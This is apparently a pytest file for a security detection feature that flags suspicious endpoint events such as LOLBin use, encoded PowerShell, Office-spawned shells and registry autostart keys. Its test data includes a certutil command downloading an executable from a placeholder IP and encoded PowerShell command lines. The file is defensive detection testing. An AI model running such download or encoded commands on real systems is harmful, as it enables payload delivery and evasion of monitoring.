"""Unit tests for ``endpoint_signals`` in ``lsadra.features.rule_features``."""

from __future__ import annotations

import pytest

from lsadra.features.rule_features import endpoint_signals


def test_known_lolbin_positive_and_negative() -> None:
    lolbin = endpoint_signals(
        "process_start", {"process_name": r"C:\Windows\System32\certutil.exe"}
    )
    benign = endpoint_signals("process_start", {"process_name": r"C:\Windows\System32\notepad.exe"})

    assert lolbin["known_lolbin"] == 1
    assert benign["known_lolbin"] == 0


def test_suspicious_cmdline_positive_and_negative() -> None:
    suspicious = endpoint_signals(
        "process_start",
        {
            "process_name": "powershell.exe",
            "cmdline": "powershell.exe -Command [System.Convert]::FromBase64String('ZGVtbw==')",
        },
    )
    benign = endpoint_signals(
        "process_start",
        {
            "process_name": "cmd.exe",
            "cmdline": "cmd.exe /c echo hello.demo",
        },
    )

    assert suspicious["suspicious_cmdline"] == 1
    assert benign["suspicious_cmdline"] == 0


def test_encoded_command_positive_and_negative() -> None:
    encoded_flag = endpoint_signals(
        "process_start",
        {
            "process_name": "powershell.exe",
            "cmdline": "powershell.exe -NoProfile -EncodedCommand ZABlAG0AbwA=",
        },
    )
    encoded_len = endpoint_signals(
        "process_start",
        {
            "process_name": "python3",
            "encoded_command_len": 24,
        },
    )
    plain = endpoint_signals(
        "process_start",
        {
            "process_name": "powershell.exe",
            "cmdline": "powershell.exe -NoProfile -Command Get-Date",
        },
    )

    assert encoded_flag["encoded_command"] == 1
    assert encoded_len["encoded_command"] == 1
    assert plain["encoded_command"] == 0


def test_unusual_parent_positive_and_negative() -> None:
    suspicious = endpoint_signals(
        "process_start",
        {
            "parent_process": r"C:\Program Files\Microsoft Office\WINWORD.EXE",
            "process_name": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        },
    )
    normal = endpoint_signals(
        "process_start",
        {
            "parent_process": r"C:\Windows\explorer.exe",
            "process_name": r"C:\Windows\System32\notepad.exe",
        },
    )

    assert suspicious["unusual_parent"] == 1
    assert normal["unusual_parent"] == 0


@pytest.mark.parametrize(
    ("path", "expected_writable", "expected_hidden", "expected_windows"),
    [
        ("/tmp/payload.sh", 1, 0, 0),  # noqa: S108 - attacker path under test, not a file we open
        (r"C:\Users\Public\agent.exe", 1, 0, 1),
        ("/home/alice.demo/.cache/runner", 1, 1, 0),
        ("/opt/app.demo/.hidden/worker", 0, 1, 0),
        ("/usr/bin/python3", 0, 0, 0),
        (r"C:\Windows\System32\svchost.exe", 0, 0, 1),
    ],
)
def test_artifact_location_and_platform_flags(
    path: str, expected_writable: int, expected_hidden: int, expected_windows: int
) -> None:
    signals = endpoint_signals("file_write", {"file_path": path})

    assert signals["artifact_in_user_writable_dir"] == expected_writable
    assert signals["artifact_in_hidden_dir"] == expected_hidden
    assert signals["windows_artifact"] == expected_windows


def test_registry_autostart_and_service_keys() -> None:
    autostart = endpoint_signals(
        "registry_set",
        {"registry_key": r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run\DemoUpdater"},
    )
    service = endpoint_signals(
        "registry_set",
        {"registry_key": r"HKLM\System\CurrentControlSet\Services\DemoSvc"},
    )
    unrelated = endpoint_signals(
        "registry_set",
        {"registry_key": r"HKLM\Software\Vendor.demo\App\Settings"},
    )

    assert autostart["registry_autostart_key"] == 1
    assert autostart["registry_service_key"] == 0
    assert autostart["windows_artifact"] == 1

    assert service["registry_service_key"] == 1
    assert service["registry_autostart_key"] == 0
    assert service["windows_artifact"] == 1

    assert unrelated["registry_autostart_key"] == 0
    assert unrelated["registry_service_key"] == 0


def test_explicit_attributes_override_inferred_signals() -> None:
    overridden_false = endpoint_signals(
        "process_start",
        {
            "process_name": "certutil.exe",
            "parent_process": "winword.exe",
            "cmdline": "certutil.exe -urlcache -f http://192.0.2.10/demo.exe",
            "known_lolbin": False,
            "suspicious_cmdline": False,
            "unusual_parent": False,
        },
    )
    overridden_true = endpoint_signals(
        "process_start",
        {
            "process_name": "notepad.exe",
            "known_lolbin": True,
            "suspicious_cmdline": True,
            "unusual_parent": True,
        },
    )

    assert overridden_false["known_lolbin"] == 0
    assert overridden_false["suspicious_cmdline"] == 0
    assert overridden_false["unusual_parent"] == 0

    assert overridden_true["known_lolbin"] == 1
    assert overridden_true["suspicious_cmdline"] == 1
    assert overridden_true["unusual_parent"] == 1


def test_artifact_path_is_truncated_to_512_chars() -> None:
    long_path = "/tmp/" + ("a" * 600)  # noqa: S108 - synthetic path, never opened
    signals = endpoint_signals("file_write", {"file_path": long_path})

    assert len(signals["artifact_path"]) == 512
    assert signals["artifact_path"] == long_path[:512]
